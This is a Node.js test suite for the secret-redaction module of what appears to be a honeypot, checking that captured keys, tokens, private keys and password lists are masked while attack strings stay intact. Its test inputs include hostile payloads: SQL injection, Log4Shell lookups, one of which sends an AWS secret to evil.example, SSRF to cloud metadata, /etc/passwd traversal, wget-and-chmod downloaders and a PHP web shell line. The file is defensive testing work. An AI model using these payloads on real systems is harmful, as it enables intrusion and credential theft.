import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { startApp } from '../src/app.js';
import { loadConfig } from '../src/config.js';
import { makeCensor } from '../src/capture.js';

const apps = [], censors = [];
before(async () => {
  for (const compact of ['', '1']) {
    const app = await startApp(loadConfig({ TRAP_PORT: '0', DASH_PORT: '0', TRAP_DATA_DIR: await mkdtemp(join(tmpdir(), 'traphouse-')), TRAP_COMPACT: compact }), 'a-secret-for-the-tests-0123456789abcdef');
    apps.push(app); censors.push(makeCensor(app.world));
  }
});
after(() => Promise.all(apps.map((a) => a.close())));
const each = (f) => censors.forEach((c, i) => f(c, apps[i].world));
// Put together here, so that no scanner takes them for real ones.
const fill = (n, set = 'aB3dE5gH7j') => set.repeat(Math.ceil(n / set.length)).slice(0, n);
const KEYS = {
  aws: `AKIA${fill(16, 'QW2ER3TY')}`, github: `ghp_${fill(36)}`, pat: `github_pat_${fill(60)}`, gitlab: `glpat-${fill(20)}`, slack: `xoxb-${fill(12, '123456')}-${fill(24)}`,
  model: `sk-ant-api03-${fill(80)}`, pay: `sk_live_${fill(24)}`, maps: `AIza${fill(35)}`, npm: `npm_${fill(36)}`, mail: `SG.${fill(22)}.${fill(43)}`,
};

test('keys of known makers are hidden wherever they stand', () => each((c) => {
  for (const [name, key] of Object.entries(KEYS)) for (const s of [key, `my key is ${key}, take it`, `{"note":"${key}"}`, `/x?q=${key}&b=1`, `/x?q=a%3D${key}`, `curl -H 'X: ${key}' http://x.example`]) {
    const out = c.text(s);
    assert.ok(!out.includes(key.slice(-12)) && /\[hidden:\w{10}\]/.test(out), `${name}: ${out}`);
  }
  assert.equal(c.text(`a ${KEYS.aws}`), c.text(`a ${KEYS.aws}`));
  const jwt = `eyJ${fill(20)}.eyJ${fill(40)}.${fill(43)}`, out = c.text(`x ${jwt} y`);
  assert.ok(out.startsWith(`x eyJ${fill(20)}.[hidden:`) && out.endsWith('] y'), out);
}));

test('keys and passwords are known by the name in front of them', () => each((c, world) => {
  for (const s of ['aws_secret_access_key = zzTOPzz/zz+zzzzzzzz', 'password: zzTOPzz', "$password = 'zzTOPzz';", 'api_key: zzTOPzz0123456789abcd', '"accessToken" : "zzTOPzz0123456789abcd"', 'curl -H "Authorization: Bearer zzTOPzz0123456789abcd"', 'postgres://bob:zzTOPzz@db.example/x', 'u=https%3A%2F%2Fbob%3AzzTOPzz%40db.example']) assert.ok(!c.text(s).includes('zzTOP'), c.text(s));
  const own = world.cred('api', '0123abcd');
  for (const s of [`token=${own}`, `Authorization: Bearer ${own}`, `https://bob:${own}@x.example/`]) assert.equal(c.text(s), s, 'own bait is kept');
}));

test('private keys are hidden, also in JSON, in a form and cut off', () => each((c) => {
  const body = [fill(64), fill(64, 'Zz9Yy8Xx'), fill(20)];
  for (const kind of ['RSA ', 'OPENSSH ', 'EC ', '']) for (const nl of ['\n', '\\n', '%0A']) {
    const key = [`-----BEGIN ${kind}PRIVATE KEY-----`, ...body, `-----END ${kind}PRIVATE KEY-----`].join(nl);
    for (const s of [key, `{"k":"${key}","n":5}`, `my_secret=${key}&b=1`]) { const out = c.text(s); assert.ok(!/aB3d|Zz9Y/.test(out) && /hidden/.test(out) && (s.startsWith('my_') || /BEGIN/.test(out)), out); }
    assert.ok(c.text(`{"k":"${key}","n":5}`).endsWith('","n":5}'));
    assert.ok(!/aB3d|Zz9Y/.test(c.text(key.slice(0, 120))));
  }
}));

test('lists of names and passwords are hidden, whatever they stand in', () => each((c) => {
  const names = ['anna', 'bob', 'carl', 'dora'], list = names.map((n, i) => `${n}:pw${i}Hidden!`);
  for (const [nl, wrap] of [['\n', (x) => x], ['\r\n', (x) => x], ['\n', (x) => `data=${x}`], ['\n', (x) => `--x\r\nContent-Disposition: form-data; name="f"\r\n\r\n${x}\r\n--x--`], ['\\n', (x) => `{"list":"${x}","n":5}`], ['%0A', (x) => `a=1&list=${x.replaceAll(':', '%3A')}&n=5`]]) {
    const s = wrap(list.join(nl)), out = c.text(s);
    assert.ok(!/Hidden!/.test(out), out);
    for (const n of names) assert.ok(out.includes(n), out);
    assert.equal(out.replace(/\[hidden:\w+\]/g, '*'), s.replace(/pw\dHidden!/g, '*'), 'the rest stays');
  }
  for (const sep of [':', ';', '|', ',']) { const out = c.text(names.map((n) => `${n}@post.example${sep}topHidden1`).join('\n')); assert.ok(!/topHidden|anna/.test(out) && /@post\.example/.test(out), out); }
  assert.doesNotMatch(c.text('try anna@post.example:oneHidden now'), /anna|oneHidden/);
}));

test('mailboxes are hidden in every request, but not those of the maze', () => each((c, world) => {
  const out = c.body('{"to":"Anna.Berg@post.example","q":"anna.berg%40post.example"}', false).text, marks = out.match(/\[hidden:\w+\]/g);
  assert.ok(!/anna/i.test(out) && marks.length === 2 && marks[0] === marks[1], out);
  const host = String(world.base).replace(/:\d+$/, '');
  if (/\.[a-z]+$/.test(host)) assert.equal(c.text(`anna@mail.${host}`), `anna@mail.${host}`);
  assert.equal(c.header('user-agent', 'GoodBot/1.0 (+bot@search.example)'), 'GoodBot/1.0 (+bot@search.example)');
  assert.doesNotMatch(c.header('x-note', 'bot@search.example'), /bot@/);
}));

test('attacks stay readable', () => each((c) => {
  for (const s of ["/a?id=1' OR 1=1--", '${jndi:ldap://203.0.113.7:1389/a}', 'http://known.example:80@169.254.169.254/latest', 'http://known.example@evil.example/', 'http://known.example:80@evil.example/', '../../../../etc/passwd', 'cd /tmp; wget http://203.0.113.7/x.sh; chmod 777 x.sh', 'ssh root@203.0.113.7', 'git clone git@code.example:team/repo.git', '10.0.0.1:80\n10.0.0.2:443\n10.0.0.3:8080\n10.0.0.4:22', 'GET / HTTP/1.1\r\nHost:a.example\r\nUser-Agent:curl\r\nAccept:*/*\r\n\r\n', '{"model":"x","max_tokens": 4096,"a":"b"}', '<?php $password = $_POST["x"]; system($_GET["c"]); ?>', 'http://a.example/\nhttp://b.example/\nhttp://c.example/', ...EVIDENCE]) assert.equal(c.text(s), s);
}));

// What a review found.
const EVIDENCE = ['http://known.example@evil.example:8080/latest/meta-data', 'u=http%3A%2F%2Fknown.example%40evil.example%3A8080%2Flatest', 'http://127.0.0.1:80\\@evil.example/', 'http://localhost:80@evil.example/', 'http://google.example:80+&@127.88.23.245:22/#+@google.example:80/',
  'scp x.tgz root@post.example:loot/', '/x?access_token=1+UNION+ALL+SELECT+NULL--', '/x?token=-1+UNION+SELECT+1,2,3--', '/x?api_key=../../../../../../etc/passwd', 'docker run -v /etc/passwd:/mnt/passwd alpine',
  '/x?a=1%0D%0ALocation:%20javascript:x%0D%0ARefresh:%200%0D%0ASet-Cookie:%20crlf=1', 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/bin/sh\nbin:x:2:2:bin:/bin:/bin/sh', 'localhost:80\nlocalhost:443\nlocalhost:22', '{"password":{"$ne":null}}', 'Password: <script>alert(1)</script>', '${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY:-none}.evil.example/a}', '{"ports":["8080:80","443:443","22:22"]}', '{"images":["nginx:1.25","redis:7","node:20"]}', 'http://known.example@evil.example:x8080/a',
  '%0D%0ATransfer-Encoding:chunked%0D%0AUpgrade:h2c%0D%0AExpect:100-continue', '/x?token=1+OR+SLEEP(5)', '/x?token=1/**/UNION/**/SELECT/**/1', '/x?token=http://evil.example/x.sh'];

test('secrets behind escapes, in JSON inside JSON and in nested addresses are hidden', () => each((c) => {
  const K = 'zzTOP0123456789abcd', J = `eyJ${fill(20)}.eyJzzTOP${fill(40)}.zzTOP${fill(43)}`;
  for (const s of [
    '/x?next=%2Flogin%3Fuser%3Dbob%26password%3DzzTOPzz', '/x?next=%2Flogin%3fpassword%3dzzTOPzz%26a%3d1', 'q=%7B%22password%22%3A%22zzTOPzz%22%7D', `q=%7B%22token%22%3A%22${K}%22%7D`, `q=%7B%22api_key%22%3A%20%22${K}%22%7D`,
    '{"content":"use {\\"password\\": \\"zzTOPzz\\"} please"}', `{\\"apiKey\\":\\"${K}\\"}`, `x=%3dghp_${fill(30)}zzTOP`, `{"env":"A=1\\nghp_${fill(30)}zzTOP"}`, `\\u0022ghp_${fill(30)}zzTOP`,
    `q=%22${J}%22`, `q%3D${J}`, `q%3d${J}`, `{"a":"\\n${J}"}`, `token=${J}`, `eyJ${fill(20)}.${fill(5000)}zzTOP.zzTOP${fill(43)}`,
    `--x\r\nContent-Disposition: form-data; name="api_key"\r\n\r\n${K}\r\n--x--`, `--x\r\nContent-Disposition: form-data; name="token"\r\n\r\n${K}\r\n--x--`,
    '/cb?access_token=zzAB0123456789abcdef%2FzzTOPtail0123456789%3D%3D&b=1', '/cb?token=zzAB%2B0123456789abcdefzzTOP&b=1', '{"api_key":"zzAB0123456789abcdef\\/zzTOPtail0123456789=="}', `AWS_SESSION_TOKEN=${fill(1009)}zzTOPtail`, `AWS_SESSION_TOKEN=${fill(9000)}zzTOPtail`,
    'pass: zzTOPzz', 'DB_PASS = zzTOPzz', "'password' => 'zzTOPzz'", 'password = "my long pass zzTOP"', '<password>zzTOPzz</password>', `Authorization: Basic ${Buffer.from('bob:zzTOP').toString('base64')}`,
  ]) { const out = c.text(s); assert.ok(!/zzTOP|Ym9i/.test(out) && /\[hidden:\w{10}\]/.test(out), `${s.slice(0, 120)} -> ${out.slice(0, 200)}`); }
  for (const s of [`curl https://a.example/v1?api_key=${K}|jq .`, `(api_key=${K})`, `[token=${K}]`, `{token: ${K}}`, `\`token=${K}\``, `/x?token=${K}%23x`, `/x?token=${K}%7Cx`, `/x?next=%2Fa%3Ftoken%3D${K}%23x`, `{"api_key":"${K}$!"}`, `{"token":"123456789:AA${K}"}`,
    'postgres://bob:zz%2FzzTOP!@db.example/app', 'postgres://bob:zz%2FzzTOP%24x@db.example/app', 'smtp://anna%40post.example:zz!zzTOP$1@smtp.example:587', 'password: zz;zzTOPzz', 'password: zz&zzTOPzz', 'password = "zz\\"zzTOPx"',
    'anna@post.example:123#zzTOP', 'root@post.example:zzTOP1', 'https://a.example?u=anna@post.example:zzTOP1', '["anna:zzTOPx","bob:zzTOPy","carl:zzTOPz"]', '<wsse:Password Type="x#PasswordText">zzTOPzz</wsse:Password>', '<password><![CDATA[zzTOPzz]]></password>',
    '<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>zzTOPzz</string></value></param></params></methodCall>',
    '<value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>admin</string></value><value><string>zzTOPzz</string></value></data></array></value>']) { const out = c.text(s); assert.ok(!/zzTOP/.test(out) && /\[hidden:\w{10}\]/.test(out), `${s} -> ${out}`); }
  for (const s of ['<password>zz]zzTOP</password>', '<password><![CDATA[zz]zzTOP]]></password>', `<methodName>metaWeblog.getRecentPosts</methodName>${['1', 'admin', 'zzTOPzz'].map((x) => `<param><value><string>${x}</string></value></param>`).join('')}`]) assert.doesNotMatch(c.text(s), /zzTOP/, c.text(s));
  assert.match(c.text(`Bearer ${J}`), /^Bearer eyJ\w+\.\[hidden:\w{10}\]$/); assert.match(c.text('x Bearer zzTOP0123456789a'), /^x Bearer \[hidden:\w{10}\]$/);
  assert.equal(c.raw('Cookie: password=zzTOP; sid=a'), `Cookie: password=${c.header('password', 'zzTOP')}; sid=${c.header('password', 'a')}`);
  assert.match(c.text(`token=${J}`), /^token=eyJ\w+\.\[hidden:\w{10}\]$/);
  for (const name of ['apikey', 'x-apikey', 'x-auth-key', 'x-functions-key']) assert.match(c.header(name, K), /^\[hidden:\w{10}\]$/);
  assert.doesNotMatch(c.raw('GET / HTTP/9\r\nCookie: sid=zzTOP\r\nAuthorization: Basic Ym9iOnA=\r\nX-Api-Key: zzTOP\r\n\r\n'), /zzTOP|Ym9i/);
}));

test('a parameter or a port next to an address stays', () => each((c) => {
  const plain = (s) => c.text(s).replace(/\[hidden:\w+\]/g, '*');
  assert.equal(plain('url=http://a.example:8080&email=anna@post.example'), 'url=http://a.example:8080&email=*@post.example');
  assert.equal(plain('url=http://web:8080&mail=anna@post.example'), 'url=http://web:8080&mail=*@post.example');
  assert.equal(plain('{"text":"password: zzTOPzz\\nurl:${jndi:ldap://evil.example/a}"}'), '{"text":"password: *\\nurl:${jndi:ldap://evil.example/a}"}');
  assert.equal(plain('user: bob, password: zzTOPzz, host: db'), 'user: bob, password: *, host: db');
  assert.equal(plain('{"api_key":"abcdef0123456789 ${jndi:ldap://evil.example/a}"}'), '{"api_key":"* ${jndi:ldap://evil.example/a}"}');
  assert.equal(plain(`{"token":"aaaaaaaaaaaaaaaa' UNION SELECT 1,2 --"}`), `{"token":"*' UNION SELECT 1,2 --"}`);
  assert.equal(plain('{"token":"AAAAAAAAAAAAAAAAAAAA;wget http://evil.example/x.sh"}'), '{"token":"*;wget http://evil.example/x.sh"}');
  assert.equal(plain('postgres://bob:pw@db.example:5432/app'), 'postgres://bob:*@db.example:5432/app');
  assert.equal(plain('a=anna%40post.example%3Atop1&b=2'), 'a=*%40post.example%3A*&b=2');
  assert.equal(plain('4111 1111 1111 1111 and DE89 3704 0044 0532 0130 00'), '* and *');
  assert.doesNotMatch(c.text(`-----BEGIN PGP PRIVATE KEY BLOCK-----\n${fill(64)}\n-----END PGP PRIVATE KEY BLOCK-----`), /aB3d/);
  assert.equal(c.header('from', 'bot@search.example'), 'bot@search.example');
}));

test('one secret has one mark, and a mark is never hidden again', () => each((c, world) => {
  const mark = c.header('password', 'zzTOPzz'), own = world.cred('api', '0123abcd');
  for (const want of [`password=${mark}`, `{"password":"${mark}"}`, `export DB_PASSWORD=${mark}`, `ftp://bob:${mark}@post.example/`, `anna:${mark}\nbob:${mark}\ncarl:${mark}`]) {
    assert.equal(c.text(want.replaceAll(mark, 'zzTOPzz')), want); assert.equal(c.text(want), want);
  }
  assert.equal(c.text(`curl http://${mark}@evil.example/x.sh`), `curl http://${mark}@evil.example/x.sh`);
  for (const s of [`password=${own}`, `{"password":"${own}"}`]) assert.equal(c.text(s), s);
  const key = (nl) => c.text(`-----BEGIN PRIVATE KEY-----${nl}${fill(64)}${nl}-----END PRIVATE KEY-----`);
  assert.equal(key('\n'), key('\\n')); assert.equal(key('\n'), key('%0A'));
}));

test('lists with small faults are hidden as well', () => each((c) => {
  const lines = ['anna', 'bob', 'carl', 'dora', 'jörg'].map((n, i) => `${n}:zzTOP${i}`);
  for (const s of [lines.join(' \n'), lines.join('\n\n'), `${lines.slice(0, 3).join('\n')}\nwhat is this\n${lines.slice(3).join('\n')}`, JSON.stringify(lines), `{"a":${JSON.stringify(lines)},"n":1}`, lines.map((l) => `host${l}`).join('\n')]) assert.doesNotMatch(c.text(s), /zzTOP/, `${s} -> ${c.text(s)}`);
}));

test('no input is slow', () => each((c) => {
  for (const s of ['sk-', 'eyJ-', 'eyJaaaaaaaa.', 'token', 'token=', 'secret ', 'a@', 'a@a.', 'a:b\n', 'a:b\\n', 'a@a.aa:', '://a:', '-----BEGIN PRIVATE KEY-----', '-----BEGIN ', 'a%40', 'AKIA', 'x\n', '=a:', 'a.a.', '\\r', '%0D', 'bearer ', 'SG.', 'pass=', 'pass="', 'token="', 'token=a', 'password%3D', '"a:1",', '@a.aa:1', 'http://a:', 'basic aaaaaa ', '<secret>', 'token=!', '<string>a</string></value><value>', '<password a', 'password="\\"', '://a:b%2F', '<methodName>wp.x<string>', '<methodName>wp.x</string></value><value><string>', 'password: ,', 'http://a:1&@', 'eyJaaaaaaaaaaaa']) {
    // Time on the processor: other tests run at the same time.
    const began = process.cpuUsage(); c.text(s.repeat(65536 / s.length)); const { user, system } = process.cpuUsage(began), ms = (user + system) / 1000;
    assert.ok(ms < 700, `${JSON.stringify(s)}: ${Math.round(ms)} ms`);
  }
}));

// A run of commas is where the value ends: the whole run has to be looked at to know
// that. Read at every comma it was quadratic, and 65 KB of them cost half a second.
test('a long run of commas inside a value is read in one pass', () => each((c) => {
  const cost = (s) => { let best = Infinity; for (let i = 0; i < 3; i++) { const began = process.cpuUsage(); c.body(s, false); const { user, system } = process.cpuUsage(began); best = Math.min(best, (user + system) / 1000); } return best; };
  const plain = `password: ${'a'.repeat(65000)}x`, attack = `password: ${','.repeat(65000)}x`;
  assert.ok(cost(attack) < cost(plain) * 4 + 25, `${Math.round(cost(attack))} ms vs ${Math.round(cost(plain))} ms`);
}));
